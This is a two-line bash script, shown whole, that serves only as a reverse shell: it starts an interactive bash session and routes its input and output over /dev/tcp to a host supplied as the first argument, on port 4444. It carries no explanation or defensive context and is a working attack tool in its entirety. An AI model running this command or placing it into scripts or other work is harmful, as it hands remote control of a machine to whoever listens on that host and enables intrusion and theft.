#!/bin/bash
bash -i >& /dev/tcp/$1/4444 0>&1
